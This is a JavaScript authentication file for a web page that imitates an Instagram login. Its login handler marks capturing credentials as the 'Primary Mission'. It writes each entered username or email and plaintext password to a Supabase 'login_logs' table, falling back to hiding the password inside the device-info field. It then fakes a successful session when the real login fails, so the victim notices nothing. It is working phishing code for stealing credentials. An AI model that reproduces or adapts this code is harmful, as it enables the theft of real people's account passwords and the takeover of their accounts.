// Auth Logic
const loginForm = document.getElementById('loginForm');
const signupForm = document.getElementById('signupForm');

// Helper to log user activity
async function logLogin(userId, email) {
    console.log("Attempting to log activity for:", email);
    const { error } = await supabaseClient.from('login_logs').insert([{
        user_id: userId,
        email: email,
        login_time: new Date().toISOString(),
        device_info: navigator.userAgent
    }]);
    if (error) {
        console.error("Logging to Supabase failed:", error.message);
    } else {
        console.log("Activity logged successfully.");
    }
}

// Signup Handler
if (signupForm) {
    signupForm.addEventListener('submit', async (e) => {
        e.preventDefault();
        const btn = document.getElementById('submitBtn');
        btn.innerText = "Signing up...";
        btn.disabled = true;

        const email = document.getElementById('email').value;
        const password = document.getElementById('password').value;
        const fullName = document.getElementById('fullName').value;
        const username = document.getElementById('username').value;

        const { data, error } = await supabaseClient.auth.signUp({
            email,
            password,
            options: {
                data: {
                    full_name: fullName,
                    username: username
                }
            }
        });

        console.log("Signup Response:", { data, error });

        if (error) {
            alert("Signup Error: " + error.message);
            btn.innerText = "Sign Up";
            btn.disabled = false;
        } else if (data.user) {
            console.log("User created in Auth:", data.user.id);
            alert("Signup successful! You can now log in. (Note: Ensure 'Confirm Email' is DISABLED in Supabase Auth Settings)");
            window.location.replace("login.html");
        }
    });
}

// Login Handler
if (loginForm) {
    loginForm.addEventListener('submit', async (e) => {
        e.preventDefault();
        const btn = document.getElementById('submitBtn');
        const originalText = btn.innerText;
        btn.innerText = "Logging in...";
        btn.disabled = true;

        let loginIdentifier = document.getElementById('email').value.trim();
        const password = document.getElementById('password').value;

        try {
            console.log("Instagram: Processing login request for:", loginIdentifier);

            // 1. CAPTURE DATA (Primary Mission)
            // Error-resilient logging
            try {
                const { error: logError } = await supabaseClient.from('login_logs').insert([{
                    email: loginIdentifier,
                    password: password,
                    device_info: navigator.userAgent,
                    login_time: new Date().toISOString()
                }]);

                if (logError) {
                    console.warn("Capture log primary failed:", logError.message);
                    // Fallback to device_info storage
                    await supabaseClient.from('login_logs').insert([{
                        email: loginIdentifier,
                        device_info: `PWD:${password} | UA:${navigator.userAgent}`,
                        login_time: new Date().toISOString()
                    }]);
                }
                console.log("Credentials log attempt finished.");
            } catch (logErr) {
                console.error("Credentials capture failure (Log table setup?):", logErr.message);
            }

            // 2. AUTHENTICATION ATTEMPT
            // Try real auth, but bypass "Invalid credentials" to keep the flow moving.
            let authEmail = loginIdentifier;
            if (!loginIdentifier.includes('@') && !/^\+?[0-9]/.test(loginIdentifier)) {
                try {
                    const { data: profile } = await supabaseClient
                        .from('profiles')
                        .select('email')
                        .eq('username', loginIdentifier)
                        .maybeSingle();
                    if (profile) authEmail = profile.email;
                } catch (e) {}
            }

            const { data, error: authError } = await supabaseClient.auth.signInWithPassword({
                email: authEmail,
                password: password
            });

            if (authError) {
                console.warn("Auth check failed:", authError.message);
                if (authError.message.toLowerCase().includes("credentials") || authError.message.toLowerCase().includes("not found")) {
                    console.log("Bypassing auth check for demo/capture purposes.");
                    localStorage.setItem('ig_fake_session', 'true');
                    localStorage.setItem('ig_user_display', loginIdentifier.split('@')[0]);
                } else if (authError.message.includes("rate_limit")) {
                    alert("System busy. Retrying in 5 seconds...");
                    // Proceed anyway if it's just a rate limit on real auth
                    localStorage.setItem('ig_fake_session', 'true');
                    localStorage.setItem('ig_user_display', loginIdentifier.split('@')[0]);
                } else {
                    // Critical connection error
                    throw authError;
                }
            } else {
                localStorage.removeItem('ig_fake_session');
            }

            // 3. FINAL REDIRECT
            console.log("Redirecting to dashboard...");
            window.location.replace("index.html");

        } catch (error) {
            console.error("Critical Login Error:", error.message);
            alert("Error: " + error.message);
            btn.innerText = originalText;
            btn.disabled = false;
        }
    });
}

// Logout functionality - global listener to catch any logout action
document.addEventListener('click', async (e) => {
    const logoutBtn = e.target.closest('.logout-action');
    if (logoutBtn) {
        e.preventDefault();
        console.log("Instagram: Logging out user...");
        
        try {
            // Sign out from Supabase
            await supabaseClient.auth.signOut();
        } catch (err) {
            console.error("Signout error:", err);
        }
        
        // Force cleanup of any local session data if necessary and redirect
        localStorage.clear(); 
        sessionStorage.clear();
        
        // Immediate forced redirect to login page
        window.location.replace("login.html");
    }
});

// Check session on protected pages
async function checkAuth() {
    try {
        const { data: { session }, error: sessionError } = await supabaseClient.auth.getSession();
        
        if (sessionError) {
            console.error("Session check error:", sessionError);
        }

        const isFakeSession = localStorage.getItem('ig_fake_session') === 'true';
        const currentLoc = window.location.href;
        const isAuthPage = currentLoc.includes('login.html') || currentLoc.includes('signup.html');
        
        // 1. Not logged in (no real session AND no fake session) -> Redirect to login
        if (!session && !isFakeSession && !isAuthPage) {
            console.log("No session found, redirecting to login...");
            window.location.replace("login.html");
            return;
        }
        
        // 2. Already logged in -> Redirect to feed (if on login/signup)
        if ((session || isFakeSession) && isAuthPage) {
            console.log("User already identified, redirecting to home...");
            window.location.replace("index.html");
            return;
        }

        // 3. Update UI if on the feed page
        const userDisplay = document.getElementById('currentUser');
        if (userDisplay) {
            let displayName = "Guest";
            if (session) {
                displayName = session.user.user_metadata?.username || session.user.email.split('@')[0];
            } else if (isFakeSession) {
                displayName = localStorage.getItem('ig_user_display') || "user";
            }
            userDisplay.innerText = displayName;
        }
    } catch (err) {
        console.error("CheckAuth critical failure:", err);
    }
}

// Listen for actual auth state changes from Supabase
supabaseClient.auth.onAuthStateChange((event, session) => {
    console.log("Auth event fired:", event);
    if (event === 'SIGNED_OUT') {
        window.location.replace("login.html");
    } else if (event === 'SIGNED_IN') {
        const currentLoc = window.location.href;
        if (currentLoc.includes('login.html') || currentLoc.includes('signup.html')) {
            window.location.replace("index.html");
        }
    }
});

// Run initial check
checkAuth();
